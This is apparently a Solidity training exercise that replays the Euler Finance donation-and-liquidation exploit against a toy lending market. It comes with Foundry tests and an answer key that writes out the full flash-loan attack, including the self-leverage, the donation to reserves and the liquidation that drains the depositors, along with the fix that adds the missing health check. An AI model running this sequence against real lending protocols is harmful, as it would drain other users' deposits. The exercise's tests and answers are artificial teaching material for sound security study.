# Problem 1325: Euler Finance Replay: Donate Yourself Underwater, Then Liquidate

- **Difficulty:** Hard
- **Topics:** incident replay, lending health checks, self-leverage, liquidation discount, flash loans, missing invariant check, exploit and fix tests in Foundry
- **Source:** Original · [BlockSec: Euler Finance exploit, root cause analysis](https://blocksec.com/blog/defi-exploit-analysis-root-cause-euler-s-200m), [Rekt: Euler Finance](https://rekt.news/euler-rekt/), [Foundry: expectRevert](https://getfoundry.sh/reference/cheatcodes/expect-revert)

## Real-world context

**From interviews:** an application challenge for security researchers that asks for a `tx.value` and `tx.data` that make a call to an already deployed contract succeed, and that tells candidates "Please use Foundry or similar tools to run local tests." ([OtterSec: Security Researcher application challenge](https://osec.io/careers/security-researcher)).

The Euler exploit is a sequence of calls that are each legal and together break an invariant. At work you
reproduce such a sequence in Foundry, assert the exact loss, then patch the contract and assert that the
same sequence now reverts with a precise error.

## Problem

On 13 March 2023 Euler Finance lost roughly 200 million USD in a series of transactions. The root cause was
a missing liquidity check in its `donateToReserves` function: a user could give away collateral while
owing debt, and nothing verified that the account was still solvent afterwards. The attacker flash-loaned
30 million DAI, deposited 20 million of it, used Euler's self-borrow (`mint`) to build a position with
roughly ten times leverage, donated part of the collateral to the reserves so the position became
underwater, and then liquidated that position from a second contract. The liquidation discount grows as the
health score falls, so the liquidator received more collateral than the debt it took over, and it withdrew
the cash that other depositors had put in. Amounts, parameters and code below are simplified; the missing
check is the real root cause.

`EulerMarketVulnerable1325` (given) is a one-asset market. Token amounts are 18-decimal DAI, collateral and
debt are tracked 1:1 in token units, and there is no interest.

- `deposit(amount)` pulls DAI and raises the caller's `collateral`. `withdraw(amount)` lowers it and sends
  the DAI. `repay(amount)` pulls DAI and lowers the caller's `debt`.
- `mint(amount)` is the self-borrow: it raises both `collateral` and `debt` of the caller by `amount` and
  moves no tokens.
- `healthBps(account) = collateral * 9_500 / debt` (infinite without debt). An account is healthy when
  `healthBps >= 10_000`. `mint` and `withdraw` revert `Unhealthy(account)` when they would leave the caller
  unhealthy.
- `donateToReserves(amount)` lowers the caller's `collateral` and raises `reserves`.
- `liquidate(violator, repayAmount)`: reverts `SelfLiquidation()` if `violator == msg.sender` and
  `NotLiquidatable(violator)` if the violator is healthy. Otherwise the discount is
  `min(2_000, 10_000 - healthBps)` basis points, `repay = min(repayAmount, debt[violator])`, and the
  collateral seized is `repay * 10_000 / (10_000 - discount)`. If that exceeds the violator's collateral,
  seize all of it and recompute `repay = seized * (10_000 - discount) / 10_000`. Debt and collateral move
  from the violator to the caller, who must end healthy (`Unhealthy(caller)` otherwise).

The market holds the 25,000 DAI of Alice and the 15,000 DAI of Bob. `FlashLender1325` (given) lends DAI for
a fee of 9 basis points and reverts `NotRepaid()` if the loan plus fee is not back at the end of the call;
it calls `onFlashLoan(amount, fee)` on the borrower. `EulerLiquidator1325` (given) is the attacker's second
account: `liquidateAndCashOut(market, violator, to)` liquidates with `repayAmount = type(uint256).max`,
withdraws the market's entire DAI balance and sends it to `to`.

Do two things:

1. **Exploit.** Write `EulerAttacker1325.onFlashLoan(amount, fee)` (`attack` already requests a 30,000 DAI
   loan). In this order, with the attacker contract as the violator: approve the market for DAI;
   `deposit(20_000 ether)`; `mint(380_000 ether)` (the most the 95% factor allows); `repay(10_000 ether)`
   with the DAI that is left; `mint(200_000 ether)` (the most allowed again); `donateToReserves(120_000
   ether)`; `liquidator.liquidateAndCashOut(market, address(this), address(this))`; then repay
   `amount + fee` to the lender.
2. **Fix.** `EulerMarket1325` starts as a copy of the vulnerable market. Make `donateToReserves` revert
   `Unhealthy(msg.sender)` when the donation would leave the donor unhealthy. Healthy donors still donate.

## Examples

```text
start: market cash 40_000 (Alice 25_000, Bob 15_000), lender 100_000, attacker 0 DAI

step                       attacker collateral / debt   market cash   attacker DAI
flash loan 30_000                        0 / 0              40_000        30_000
deposit 20_000                      20_000 / 0              60_000        10_000
mint 380_000                       400_000 / 380_000        60_000        10_000
repay 10_000                       400_000 / 370_000        70_000             0
mint 200_000                       600_000 / 570_000        70_000             0
donate 120_000                     480_000 / 570_000        70_000             0   health 8_000 bps
liquidate (second account)               0 / 186_000        70_000             0   discount 2_000 bps
                                   the liquidator now holds 480_000 collateral and 384_000 debt
cash out + repay 30_027                                          0        39_973

vulnerable market: the attacker ends with 39_973 DAI, the market holds 0 DAI, Alice and Bob are still
                   credited 25_000 and 15_000, and 186_000 of debt has no collateral behind it
fixed market:      donateToReserves(120_000 ether) reverts Unhealthy(attacker); the market keeps
                   its 40_000 DAI and the lender its 100_000
fixed market:      Carol deposits 1_000 and mints 5_000 (health 11_400): donating 700 works,
                   donating 1_000 reverts Unhealthy(carol)
```

## Constraints

- Amounts in the tests stay below 2^100, so no intermediate product overflows.
- Only `EulerAttacker1325.onFlashLoan` and `EulerMarket1325.donateToReserves` are yours; do not edit the
  vulnerable market, the lender, the liquidator or the tests.

## Hints

1. Self-leverage first: after `deposit` and `mint` the account sits exactly on the health limit, and
   repaying a little debt buys room for a second `mint`.
2. Which single call is allowed to push an account below health without any check? That call is the whole
   exploit, and the same call is where the fix belongs.
3. `liquidateAndCashOut` is given, so your last steps are to call it and to give the flash loan back.

## Starter code

Write your code in [`solidity/src/practice/p1325_euler_donation_liquidation_replay.sol`](../solidity/src/practice/p1325_euler_donation_liquidation_replay.sol) (replace every `revert("Write your solution here");`, keep the tests unchanged), then run:

```bash
cd solidity
forge test --match-path src/practice/p1325_euler_donation_liquidation_replay.sol -vv
```

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20Errors} from "@openzeppelin/contracts/interfaces/draft-IERC6093.sol";

contract DaiToken1325 is ERC20 {
    constructor() ERC20("Dai Stablecoin", "DAI") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IEulerMarket1325 {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function mint(uint256 amount) external;
    function repay(uint256 amount) external;
    function donateToReserves(uint256 amount) external;
    function liquidate(address violator, uint256 repayAmount) external;
    function collateral(address account) external view returns (uint256);
    function debt(address account) external view returns (uint256);
    function reserves() external view returns (uint256);
}

interface IFlashBorrower1325 {
    function onFlashLoan(uint256 amount, uint256 fee) external;
}

/// Given: a flash lender with a fee of 9 basis points.
contract FlashLender1325 {
    error NotRepaid();

    uint256 public constant FEE_BPS = 9;

    DaiToken1325 public immutable dai;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function flashLoan(uint256 amount) external {
        uint256 balanceBefore = dai.balanceOf(address(this));
        uint256 fee = amount * FEE_BPS / 10_000;
        dai.transfer(msg.sender, amount);
        IFlashBorrower1325(msg.sender).onFlashLoan(amount, fee);
        if (dai.balanceOf(address(this)) < balanceBefore + fee) revert NotRepaid();
    }
}

/// Given: the market as it was exploited. `donateToReserves` has no health check.
contract EulerMarketVulnerable1325 is IEulerMarket1325 {
    error Unhealthy(address account);
    error SelfLiquidation();
    error NotLiquidatable(address violator);
    error InsufficientCollateral();
    error RepayTooMuch();

    uint256 internal constant BPS = 10_000;
    /// Weight of collateral when it backs a debt in the same asset (95%).
    uint256 internal constant COLLATERAL_FACTOR_BPS = 9_500;
    uint256 internal constant MAX_DISCOUNT_BPS = 2_000;

    DaiToken1325 public immutable dai;
    mapping(address account => uint256) public collateral;
    mapping(address account => uint256) public debt;
    uint256 public reserves;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function healthBps(address account) public view returns (uint256) {
        uint256 owed = debt[account];
        if (owed == 0) return type(uint256).max;
        return collateral[account] * COLLATERAL_FACTOR_BPS / owed;
    }

    function _isHealthy(address account) internal view returns (bool) {
        return healthBps(account) >= BPS;
    }

    function deposit(uint256 amount) external {
        dai.transferFrom(msg.sender, address(this), amount);
        collateral[msg.sender] += amount;
    }

    function withdraw(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
        dai.transfer(msg.sender, amount);
    }

    function mint(uint256 amount) external {
        collateral[msg.sender] += amount;
        debt[msg.sender] += amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }

    function repay(uint256 amount) external {
        if (amount > debt[msg.sender]) revert RepayTooMuch();
        dai.transferFrom(msg.sender, address(this), amount);
        debt[msg.sender] -= amount;
    }

    function donateToReserves(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        reserves += amount;
    }

    function liquidate(address violator, uint256 repayAmount) external {
        if (violator == msg.sender) revert SelfLiquidation();
        uint256 health = healthBps(violator);
        if (health >= BPS) revert NotLiquidatable(violator);
        uint256 discount = BPS - health;
        if (discount > MAX_DISCOUNT_BPS) discount = MAX_DISCOUNT_BPS;

        uint256 repaid = repayAmount > debt[violator] ? debt[violator] : repayAmount;
        uint256 seized = repaid * BPS / (BPS - discount);
        if (seized > collateral[violator]) {
            seized = collateral[violator];
            repaid = seized * (BPS - discount) / BPS;
        }
        debt[violator] -= repaid;
        debt[msg.sender] += repaid;
        collateral[violator] -= seized;
        collateral[msg.sender] += seized;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }
}

/// The fix: the same market, but a donation must leave the donor healthy.
contract EulerMarket1325 is IEulerMarket1325 {
    error Unhealthy(address account);
    error SelfLiquidation();
    error NotLiquidatable(address violator);
    error InsufficientCollateral();
    error RepayTooMuch();

    uint256 internal constant BPS = 10_000;
    /// Weight of collateral when it backs a debt in the same asset (95%).
    uint256 internal constant COLLATERAL_FACTOR_BPS = 9_500;
    uint256 internal constant MAX_DISCOUNT_BPS = 2_000;

    DaiToken1325 public immutable dai;
    mapping(address account => uint256) public collateral;
    mapping(address account => uint256) public debt;
    uint256 public reserves;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function healthBps(address account) public view returns (uint256) {
        uint256 owed = debt[account];
        if (owed == 0) return type(uint256).max;
        return collateral[account] * COLLATERAL_FACTOR_BPS / owed;
    }

    function _isHealthy(address account) internal view returns (bool) {
        return healthBps(account) >= BPS;
    }

    function deposit(uint256 amount) external {
        dai.transferFrom(msg.sender, address(this), amount);
        collateral[msg.sender] += amount;
    }

    function withdraw(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
        dai.transfer(msg.sender, amount);
    }

    function mint(uint256 amount) external {
        collateral[msg.sender] += amount;
        debt[msg.sender] += amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }

    function repay(uint256 amount) external {
        if (amount > debt[msg.sender]) revert RepayTooMuch();
        dai.transferFrom(msg.sender, address(this), amount);
        debt[msg.sender] -= amount;
    }

    function donateToReserves(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        reserves += amount;
    }

    function liquidate(address violator, uint256 repayAmount) external {
        if (violator == msg.sender) revert SelfLiquidation();
        uint256 health = healthBps(violator);
        if (health >= BPS) revert NotLiquidatable(violator);
        uint256 discount = BPS - health;
        if (discount > MAX_DISCOUNT_BPS) discount = MAX_DISCOUNT_BPS;

        uint256 repaid = repayAmount > debt[violator] ? debt[violator] : repayAmount;
        uint256 seized = repaid * BPS / (BPS - discount);
        if (seized > collateral[violator]) {
            seized = collateral[violator];
            repaid = seized * (BPS - discount) / BPS;
        }
        debt[violator] -= repaid;
        debt[msg.sender] += repaid;
        collateral[violator] -= seized;
        collateral[msg.sender] += seized;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }
}

/// Given: the attacker's second account. The market refuses self-liquidation, so the real attacker used two
/// contracts as well.
contract EulerLiquidator1325 {
    DaiToken1325 public immutable dai;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function liquidateAndCashOut(IEulerMarket1325 market, address violator, address to) external {
        market.liquidate(violator, type(uint256).max);
        uint256 cash = dai.balanceOf(address(market));
        market.withdraw(cash);
        dai.transfer(to, cash);
    }
}

/// The exploit: runs inside the flash loan.
contract EulerAttacker1325 is IFlashBorrower1325 {
    uint256 public constant LOAN = 30_000 ether;

    FlashLender1325 public immutable lender;
    DaiToken1325 public immutable dai;
    EulerLiquidator1325 public immutable liquidator;
    IEulerMarket1325 internal market;

    constructor(FlashLender1325 lender_, DaiToken1325 dai_) {
        lender = lender_;
        dai = dai_;
        liquidator = new EulerLiquidator1325(dai_);
    }

    function attack(IEulerMarket1325 market_) external {
        market = market_;
        lender.flashLoan(LOAN);
    }

    function onFlashLoan(uint256 amount, uint256 fee) external {
        revert("Write your solution here");
    }
}
```

## Tests

<details>
<summary>Show the tests used to check your solution</summary>

```solidity
contract EulerReplayTest1325 is Test {
    DaiToken1325 internal dai;
    FlashLender1325 internal lender;
    EulerMarketVulnerable1325 internal vulnerable;
    EulerMarket1325 internal fixedMarket;
    address internal alice = makeAddr("alice");
    address internal bob = makeAddr("bob");
    address internal carol = makeAddr("carol");

    function setUp() public {
        dai = new DaiToken1325();
        lender = new FlashLender1325(dai);
        vulnerable = new EulerMarketVulnerable1325(dai);
        fixedMarket = new EulerMarket1325(dai);
        dai.mint(address(lender), 100_000 ether);
        _deposit(IEulerMarket1325(address(vulnerable)), alice, 25_000 ether);
        _deposit(IEulerMarket1325(address(vulnerable)), bob, 15_000 ether);
        _deposit(IEulerMarket1325(address(fixedMarket)), alice, 25_000 ether);
        _deposit(IEulerMarket1325(address(fixedMarket)), bob, 15_000 ether);
    }

    function _deposit(IEulerMarket1325 market, address user, uint256 amount) internal {
        dai.mint(user, amount);
        vm.startPrank(user);
        dai.approve(address(market), amount);
        market.deposit(amount);
        vm.stopPrank();
    }

    function test_donate_then_liquidate_empties_the_vulnerable_market() public {
        EulerAttacker1325 attacker = new EulerAttacker1325(lender, dai);
        attacker.attack(IEulerMarket1325(address(vulnerable)));

        assertEq(dai.balanceOf(address(attacker)), 39_973 ether);
        assertEq(dai.balanceOf(address(vulnerable)), 0);
        assertEq(dai.balanceOf(address(lender)), 100_027 ether);

        address liquidator = address(attacker.liquidator());
        assertEq(vulnerable.reserves(), 120_000 ether);
        assertEq(vulnerable.collateral(address(attacker)), 0);
        assertEq(vulnerable.debt(address(attacker)), 186_000 ether); // bad debt nobody can collect
        assertEq(vulnerable.collateral(liquidator), 410_000 ether);
        assertEq(vulnerable.debt(liquidator), 384_000 ether);
    }

    function test_depositors_keep_claims_that_nothing_backs_any_more() public {
        EulerAttacker1325 attacker = new EulerAttacker1325(lender, dai);
        attacker.attack(IEulerMarket1325(address(vulnerable)));

        assertEq(vulnerable.collateral(alice), 25_000 ether);
        assertEq(vulnerable.collateral(bob), 15_000 ether);
        vm.prank(alice);
        vm.expectRevert(
            abi.encodeWithSelector(IERC20Errors.ERC20InsufficientBalance.selector, address(vulnerable), 0, 25_000 ether)
        );
        vulnerable.withdraw(25_000 ether);
    }

    function test_fixed_market_rejects_the_donation_that_makes_the_donor_insolvent() public {
        EulerAttacker1325 attacker = new EulerAttacker1325(lender, dai);
        vm.expectRevert(abi.encodeWithSelector(EulerMarket1325.Unhealthy.selector, address(attacker)));
        attacker.attack(IEulerMarket1325(address(fixedMarket)));

        // the whole transaction, flash loan included, was rolled back
        assertEq(dai.balanceOf(address(fixedMarket)), 40_000 ether);
        assertEq(dai.balanceOf(address(lender)), 100_000 ether);
        assertEq(dai.balanceOf(address(attacker)), 0);
        assertEq(fixedMarket.reserves(), 0);
    }

    function test_donations_are_allowed_only_while_the_donor_stays_healthy() public {
        // the same leveraged position donates freely on the vulnerable market ...
        _leverage(IEulerMarket1325(address(vulnerable)), carol);
        vm.prank(carol);
        vulnerable.donateToReserves(1_000 ether);
        assertEq(vulnerable.reserves(), 1_000 ether);

        // ... but the fixed market stops it once the donor would be underwater
        _leverage(IEulerMarket1325(address(fixedMarket)), carol);
        vm.startPrank(carol);
        vm.expectRevert(abi.encodeWithSelector(EulerMarket1325.Unhealthy.selector, carol));
        fixedMarket.donateToReserves(1_000 ether);
        fixedMarket.donateToReserves(700 ether);
        vm.stopPrank();
        assertEq(fixedMarket.reserves(), 700 ether);
        assertEq(fixedMarket.collateral(carol), 5_300 ether);
        assertEq(fixedMarket.healthBps(carol), 10_070);

        // an account without debt can always donate and still withdraw the rest
        address dave = makeAddr("dave");
        _deposit(IEulerMarket1325(address(fixedMarket)), dave, 1_000 ether);
        vm.startPrank(dave);
        fixedMarket.donateToReserves(100 ether);
        fixedMarket.withdraw(900 ether);
        vm.stopPrank();
        assertEq(dai.balanceOf(dave), 900 ether);
        assertEq(fixedMarket.reserves(), 800 ether);
    }

    /// deposit 1_000, self-borrow 5_000: collateral 6_000, debt 5_000, health 11_400 bps
    function _leverage(IEulerMarket1325 market, address user) internal {
        _deposit(market, user, 1_000 ether);
        vm.prank(user);
        market.mint(5_000 ether);
    }

    function testFuzz_a_position_at_the_leverage_limit_cannot_donate_anything(uint96 seed, uint96 gift) public {
        uint256 deposited = bound(seed, 1 ether, 1_000_000 ether);
        uint256 donation = bound(gift, 1, deposited);
        _deposit(IEulerMarket1325(address(fixedMarket)), carol, deposited);
        vm.startPrank(carol);
        fixedMarket.mint(deposited * 19); // exactly the 95% limit: collateral 20x, debt 19x
        assertEq(fixedMarket.healthBps(carol), 10_000);
        vm.expectRevert(abi.encodeWithSelector(EulerMarket1325.Unhealthy.selector, carol));
        fixedMarket.donateToReserves(donation);
        vm.stopPrank();
    }
}
```

</details>

## Answer

<details>
<summary>Show the answer</summary>

**Idea:** every function that lowers an account's collateral or raises its debt must end with a health
check, and `donateToReserves` was the one that did not. The attacker used the hole to turn a legal position
at exactly 10,000 bps into one at 8,000 bps, which is the maximum 20% liquidation discount. A second
account then liquidated the first one for 480,000 collateral against 384,000 debt and withdrew every DAI the
market held. The fix is the same one line the other functions already have; the exploit test shows the
loss, the fix test shows the same sequence reverting at the donation.

**Solidity concepts:**

- Checks-effects-interactions with a post-condition check: change the state, then verify the invariant and
  revert if it broke
  ([security considerations](https://docs.soliditylang.org/en/latest/security-considerations.html)).
- Custom errors with arguments are matched exactly by
  `vm.expectRevert(abi.encodeWithSelector(...))`
  ([expectRevert](https://getfoundry.sh/reference/cheatcodes/expect-revert)).
- A flash loan is an external call to the borrower in the middle of the lender's function; the lender
  checks its balance afterwards ([EIP-3156](https://eips.ethereum.org/EIPS/eip-3156)).
- A revert deep inside nested calls bubbles up unchanged, so the test sees `Unhealthy(attacker)` and the
  flash loan is rolled back with it.

```solidity
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.28;

import {Test} from "forge-std/Test.sol";
import {ERC20} from "@openzeppelin/contracts/token/ERC20/ERC20.sol";
import {IERC20Errors} from "@openzeppelin/contracts/interfaces/draft-IERC6093.sol";

contract DaiToken1325 is ERC20 {
    constructor() ERC20("Dai Stablecoin", "DAI") {}

    function mint(address to, uint256 amount) external {
        _mint(to, amount);
    }
}

interface IEulerMarket1325 {
    function deposit(uint256 amount) external;
    function withdraw(uint256 amount) external;
    function mint(uint256 amount) external;
    function repay(uint256 amount) external;
    function donateToReserves(uint256 amount) external;
    function liquidate(address violator, uint256 repayAmount) external;
    function collateral(address account) external view returns (uint256);
    function debt(address account) external view returns (uint256);
    function reserves() external view returns (uint256);
}

interface IFlashBorrower1325 {
    function onFlashLoan(uint256 amount, uint256 fee) external;
}

/// Given: a flash lender with a fee of 9 basis points.
contract FlashLender1325 {
    error NotRepaid();

    uint256 public constant FEE_BPS = 9;

    DaiToken1325 public immutable dai;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function flashLoan(uint256 amount) external {
        uint256 balanceBefore = dai.balanceOf(address(this));
        uint256 fee = amount * FEE_BPS / 10_000;
        dai.transfer(msg.sender, amount);
        IFlashBorrower1325(msg.sender).onFlashLoan(amount, fee);
        if (dai.balanceOf(address(this)) < balanceBefore + fee) revert NotRepaid();
    }
}

/// Given: the market as it was exploited. `donateToReserves` has no health check.
contract EulerMarketVulnerable1325 is IEulerMarket1325 {
    error Unhealthy(address account);
    error SelfLiquidation();
    error NotLiquidatable(address violator);
    error InsufficientCollateral();
    error RepayTooMuch();

    uint256 internal constant BPS = 10_000;
    /// Weight of collateral when it backs a debt in the same asset (95%).
    uint256 internal constant COLLATERAL_FACTOR_BPS = 9_500;
    uint256 internal constant MAX_DISCOUNT_BPS = 2_000;

    DaiToken1325 public immutable dai;
    mapping(address account => uint256) public collateral;
    mapping(address account => uint256) public debt;
    uint256 public reserves;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function healthBps(address account) public view returns (uint256) {
        uint256 owed = debt[account];
        if (owed == 0) return type(uint256).max;
        return collateral[account] * COLLATERAL_FACTOR_BPS / owed;
    }

    function _isHealthy(address account) internal view returns (bool) {
        return healthBps(account) >= BPS;
    }

    function deposit(uint256 amount) external {
        dai.transferFrom(msg.sender, address(this), amount);
        collateral[msg.sender] += amount;
    }

    function withdraw(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
        dai.transfer(msg.sender, amount);
    }

    function mint(uint256 amount) external {
        collateral[msg.sender] += amount;
        debt[msg.sender] += amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }

    function repay(uint256 amount) external {
        if (amount > debt[msg.sender]) revert RepayTooMuch();
        dai.transferFrom(msg.sender, address(this), amount);
        debt[msg.sender] -= amount;
    }

    function donateToReserves(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        reserves += amount;
    }

    function liquidate(address violator, uint256 repayAmount) external {
        if (violator == msg.sender) revert SelfLiquidation();
        uint256 health = healthBps(violator);
        if (health >= BPS) revert NotLiquidatable(violator);
        uint256 discount = BPS - health;
        if (discount > MAX_DISCOUNT_BPS) discount = MAX_DISCOUNT_BPS;

        uint256 repaid = repayAmount > debt[violator] ? debt[violator] : repayAmount;
        uint256 seized = repaid * BPS / (BPS - discount);
        if (seized > collateral[violator]) {
            seized = collateral[violator];
            repaid = seized * (BPS - discount) / BPS;
        }
        debt[violator] -= repaid;
        debt[msg.sender] += repaid;
        collateral[violator] -= seized;
        collateral[msg.sender] += seized;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }
}

/// The fix: the same market, but a donation must leave the donor healthy.
contract EulerMarket1325 is IEulerMarket1325 {
    error Unhealthy(address account);
    error SelfLiquidation();
    error NotLiquidatable(address violator);
    error InsufficientCollateral();
    error RepayTooMuch();

    uint256 internal constant BPS = 10_000;
    /// Weight of collateral when it backs a debt in the same asset (95%).
    uint256 internal constant COLLATERAL_FACTOR_BPS = 9_500;
    uint256 internal constant MAX_DISCOUNT_BPS = 2_000;

    DaiToken1325 public immutable dai;
    mapping(address account => uint256) public collateral;
    mapping(address account => uint256) public debt;
    uint256 public reserves;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function healthBps(address account) public view returns (uint256) {
        uint256 owed = debt[account];
        if (owed == 0) return type(uint256).max;
        return collateral[account] * COLLATERAL_FACTOR_BPS / owed;
    }

    function _isHealthy(address account) internal view returns (bool) {
        return healthBps(account) >= BPS;
    }

    function deposit(uint256 amount) external {
        dai.transferFrom(msg.sender, address(this), amount);
        collateral[msg.sender] += amount;
    }

    function withdraw(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
        dai.transfer(msg.sender, amount);
    }

    function mint(uint256 amount) external {
        collateral[msg.sender] += amount;
        debt[msg.sender] += amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }

    function repay(uint256 amount) external {
        if (amount > debt[msg.sender]) revert RepayTooMuch();
        dai.transferFrom(msg.sender, address(this), amount);
        debt[msg.sender] -= amount;
    }

    function donateToReserves(uint256 amount) external {
        if (collateral[msg.sender] < amount) revert InsufficientCollateral();
        collateral[msg.sender] -= amount;
        reserves += amount;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }

    function liquidate(address violator, uint256 repayAmount) external {
        if (violator == msg.sender) revert SelfLiquidation();
        uint256 health = healthBps(violator);
        if (health >= BPS) revert NotLiquidatable(violator);
        uint256 discount = BPS - health;
        if (discount > MAX_DISCOUNT_BPS) discount = MAX_DISCOUNT_BPS;

        uint256 repaid = repayAmount > debt[violator] ? debt[violator] : repayAmount;
        uint256 seized = repaid * BPS / (BPS - discount);
        if (seized > collateral[violator]) {
            seized = collateral[violator];
            repaid = seized * (BPS - discount) / BPS;
        }
        debt[violator] -= repaid;
        debt[msg.sender] += repaid;
        collateral[violator] -= seized;
        collateral[msg.sender] += seized;
        if (!_isHealthy(msg.sender)) revert Unhealthy(msg.sender);
    }
}

/// Given: the attacker's second account. The market refuses self-liquidation, so the real attacker used two
/// contracts as well.
contract EulerLiquidator1325 {
    DaiToken1325 public immutable dai;

    constructor(DaiToken1325 dai_) {
        dai = dai_;
    }

    function liquidateAndCashOut(IEulerMarket1325 market, address violator, address to) external {
        market.liquidate(violator, type(uint256).max);
        uint256 cash = dai.balanceOf(address(market));
        market.withdraw(cash);
        dai.transfer(to, cash);
    }
}

/// The exploit: runs inside the flash loan.
contract EulerAttacker1325 is IFlashBorrower1325 {
    uint256 public constant LOAN = 30_000 ether;

    FlashLender1325 public immutable lender;
    DaiToken1325 public immutable dai;
    EulerLiquidator1325 public immutable liquidator;
    IEulerMarket1325 internal market;

    constructor(FlashLender1325 lender_, DaiToken1325 dai_) {
        lender = lender_;
        dai = dai_;
        liquidator = new EulerLiquidator1325(dai_);
    }

    function attack(IEulerMarket1325 market_) external {
        market = market_;
        lender.flashLoan(LOAN);
    }

    function onFlashLoan(uint256 amount, uint256 fee) external {
        dai.approve(address(market), type(uint256).max);
        market.deposit(20_000 ether);
        market.mint(380_000 ether);
        market.repay(10_000 ether);
        market.mint(200_000 ether);
        market.donateToReserves(120_000 ether);
        liquidator.liquidateAndCashOut(market, address(this), address(this));
        dai.transfer(address(lender), amount + fee);
    }
}
```

Full tested solution: [`solidity/src/solutions/p1325_euler_donation_liquidation_replay.sol`](../solidity/src/solutions/p1325_euler_donation_liquidation_replay.sol)

</details>
